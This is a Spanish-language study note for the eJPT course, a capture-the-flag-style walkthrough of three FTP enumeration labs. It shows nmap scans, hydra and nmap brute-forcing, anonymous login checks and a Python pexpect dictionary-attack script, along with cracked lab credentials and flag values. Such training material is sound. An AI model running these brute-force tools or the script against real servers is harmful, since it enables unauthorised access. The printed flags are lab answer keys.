---
title: "Enumeración FTP"
aliases:
  - "FTP Enum"
  - "eJPT - Enumeración FTP"
course: eJPT
module: "1. Assessment Methodologies & Auditing"
type: lab
tags:
  - ine/ejpt/enumeration
  - ine/ejpt/enumeration/ftp
  - tipo/lab
lang: es
---

# 🔬 Enumeración FTP

> **Navegación:** [Inicio](../../../README.md) › [eJPT](../../README.md) › [1. Metodologías de Evaluación y Auditoría](../README.md) › [Enumeración](../3-enumeration.md)

**`FTP`** (**F**ile **T**ransfer **P**rotocol) es un protocolo *client-server* utilizado para transferir archivos a través de una red mediante conexiones TCP/UDP.

Requiere un canal de comandos (*command channel*) y un canal de datos (*data channel*).

El puerto por defecto de FTP es el **`21`**, que permanece abierto cuando el servicio FTP está activo para compartir datos.

```bash
sudo nmap -p21 -sV -sC -O <TARGET_IP>
```

## Lab 1

> [!example]- 🔬 [ProFTP Recon: Basics](https://attackdefense.com/challengedetails?cid=518)
> - IP objetivo: `192.217.238.3`
> - Enumeración de servidor [ProFTP](http://www.proftpd.org/)

```bash
ip -br -c a
	eth1@if170718   UP   192.217.238.2/24
```

- La IP objetivo es `192.217.238.3`

```bash
nmap 192.217.238.3
	21/tcp open  ftp
```

```bash
nmap -p21 -sV -O 192.217.238.3
```

```bash
21/tcp open  ftp     ProFTPD 1.3.5a
[...]
Service Info: OS: Unix
```

![nmap -p21](assets/image-20230215114930223.png)

> [!tip] Versión del servidor FTP
> La versión del servidor FTP es `ProFTPD 1.3.5a`.

### [ftp](https://linux.die.net/man/1/ftp)

- Probar inicio de sesión con `anonymous:anonymous`

```bash
ftp 192.217.238.3
# El inicio de sesión anonymous falló
```

- Usar `hydra` con *wordlists* de usuarios y contraseñas para comprobar si alguna credencial funciona en el servidor FTP

```bash
hydra -L /usr/share/metasploit-framework/data/wordlists/common_users.txt -P /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt 192.217.238.3 -t 4 ftp
```

```bash
[DATA] max 16 tasks per 1 server, overall 16 tasks, 7063 login tries (l:7/p:1009), ~442 tries per task
[DATA] attacking ftp://192.217.238.3:21/
[21][ftp] host: 192.217.238.3   login: sysadmin   password: 654321
[21][ftp] host: 192.217.238.3   login: rooty   password: qwerty
[21][ftp] host: 192.217.238.3   login: demo   password: butterfly
[21][ftp] host: 192.217.238.3   login: auditor   password: chocolate
[21][ftp] host: 192.217.238.3   login: anon   password: purple
[21][ftp] host: 192.217.238.3   login: administrator   password: tweety
[21][ftp] host: 192.217.238.3   login: diag   password: tigger
1 of 1 target successfully completed, 7 valid passwords found
```

![Ataque de usuario:contraseña con hydra](assets/image-20230215115946164.png)

> [!tip] Credenciales encontradas
> `sysadmin:654321`
> `rooty:qwerty`
> `demo:butterfly`
> `auditor:chocolate`
> `anon:purple`
> `administrator:tweety`
> `diag:tigger`

- Usar el [script `ftp-brute` de nmap](https://nmap.org/nsedoc/scripts/ftp-brute.html) para encontrar la contraseña de `sysadmin`

```bash
echo "sysadmin" > users
```

```bash
nmap --script ftp-brute --script-args userdb=/root/users -p21 192.217.238.3
```

```bash
21/tcp open  ftp
| ftp-brute: 
|   Accounts: 
|     sysadmin:654321 - Valid credentials
|_  Statistics: Performed 23 guesses in 6 seconds, average tps: 3.8
```

- Extraer las 7 *flags* ocultas en el servidor iniciando sesión en el servidor `ftp` con cada usuario encontrado

```bash
ftp 192.217.238.3

ftp> ls
ftp> get secret.txt
ftp> exit

root@attackdefense:~# cat secret.txt 
```

> [!success]- Revelar Flag - La flag de sysadmin es: 🚩
> `260ca9dd8a4577fc00b7bd5810298076`

> [!success]- Revelar Flag - La flag de rooty es: 🚩
> `e529a9cea4a728eb9c5828b13b22844c`

> [!success]- Revelar Flag - La flag de demo es: 🚩
> `d6a6bc0db10694a2d90e3a69648f3a03`

> [!success]- Revelar Flag - La flag de auditor es: 🚩
> `098f6bcd4621d373cade4e832627b4f6`

> [!success]- Revelar Flag - La flag de anon es: 🚩
> `1bc29b36f623ba82aaf6724fd3b16718`

> [!success]- Revelar Flag - La flag de administrator es: 🚩
> `21232f297a57a5a743894a0e4a801fc3`

> [!success]- Revelar Flag - La flag de diag es: 🚩
> `12a032ce9179c32a6c7ab397b9d871fa`

## Lab 2

> [!example]- 🔬 [VSFTPD Recon: Basics](https://attackdefense.com/challengedetails?cid=519)
> - IP objetivo: `192.119.169.3`
> - Enumeración de servidor [vsftpd](https://security.appspot.com/vsftpd.html)

```bash
ip -br -c a
	eth1@if170803   UP  192.119.169.2/24
```

- La IP objetivo es `192.119.169.3`

```bash
nmap 192.119.169.3
	21/tcp open  ftp
```

```bash
nmap -p21 -sV -O 192.119.169.3
```

```bash
21/tcp open  ftp     vsftpd 3.0.3
```

![](assets/image-20230215130759212.png)

> [!tip] Versión del servidor FTP
> Versión del servidor FTP: `vsftpd 3.0.3`

- Usar el [script `ftp-anon` de nmap](https://nmap.org/nsedoc/scripts/ftp-anon.html) para comprobar el inicio de sesión del usuario `anonymous`

```bash
nmap --script ftp-anon -p21 192.119.169.3
```

```bash
21/tcp open  ftp
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
| -rw-r--r--    1 ftp      ftp            33 Dec 18  2018 flag
|_drwxr-xr-x    2 ftp      ftp          4096 Dec 18  2018 pub
```

> [!tip] Acceso anónimo habilitado
> Se permite el inicio de sesión FTP `anonymous`.

```bash
ftp 192.119.169.3
# Usar anonymous:anonymous para iniciar sesión
```

```bash
Name (192.119.169.3:root): anonymous
    331 Please specify the password.
Password:
    230 Login successful.
Remote system type is UNIX.
Using binary mode to transfer files.

ftp> ls
ftp> get flag
ftp> exit

root@attackdefense:~# cat flag 
```

> [!success]- Revelar Flag: 🚩
> `4267bdfbff77d7c2635e4572519a8b9c`

---

## Lab 3

> [!example]- 🔬 [VSFTPD Recon: Dictionary Attack](https://attackdefense.com/challengedetails?cid=520)
> - IP objetivo: `192.14.30.3`
> - Ataque de diccionario (*dictionary attack*) contra servidor `vsftpd`
> - *El servidor FTP finaliza la sesión tras 3 intentos*

```bash
ip -br -c a
	eth1@if170888   UP   192.14.30.2/24 
```

- La IP objetivo es `192.14.30.3`

```bash
nmap 192.14.30.3
	21/tcp open  ftp
```

```bash
nmap -p21 -sV -O 192.14.30.3
```

```bash
21/tcp open  ftp     vsftpd 3.0.3
```

```bash
echo "billy" > users

nmap --script ftp-brute --script-args userdb=/root/users -p21 192.14.30.3
```

```bash
21/tcp open  ftp
| ftp-brute: 
|   Accounts: 
|     billy:carlos - Valid credentials
|_  Statistics: Performed 78 guesses in 55 seconds, average tps: 1.5
```

> [!tip] Contraseña encontrada
> La contraseña de *billy* es `carlos`

- Si el ataque de diccionario automatizado no funciona, se requiere un script personalizado para intentar los inicios de sesión, ya que el servidor finaliza la sesión tras 3 intentos fallidos.
- Por ejemplo (`e.g.`), script en Python:

```bash
nano billy.py
```

```python
import pexpect
import sys
username=sys.argv[2]
password_dict=sys.argv[3]

# Cargar el diccionario de contraseñas y eliminar saltos de línea \n
lines = [line.rstrip('\n') for line in open(password_dict)]

itr = 0
# Iterar sobre el diccionario
for password in lines:
	child = pexpect.spawn ('ftp '+sys.argv[1])
	child.expect ('Name .*: ')
	child.sendline (username)
    print "Trying with password: ",password
	child.expect ('Password:')
	child.sendline (password)
	i = child.expect (['Login successful', 'Login failed'])
	if i==1:
		#print('Login failed')
		child.kill(0)
	elif i==0:
		print "Login Successful for ",password
		print child.before
		break
```

```bash
python billy.py 192.14.30.3 billy /usr/share/metasploit-framework/data/wordlists/unix_passwords.txt
```

```bash
Login Successful for  carlos
```

- Obtener la *flag* utilizando las credenciales `billy:carlos`

```bash
ftp 192.14.30.3

ftp> ls
ftp> get flag
ftp> exit

root@attackdefense:~# cat flag
```

> [!success]- Revelar Flag: 🚩
> `c07c7a9be16f43bb473ed7b604295c0b`

---
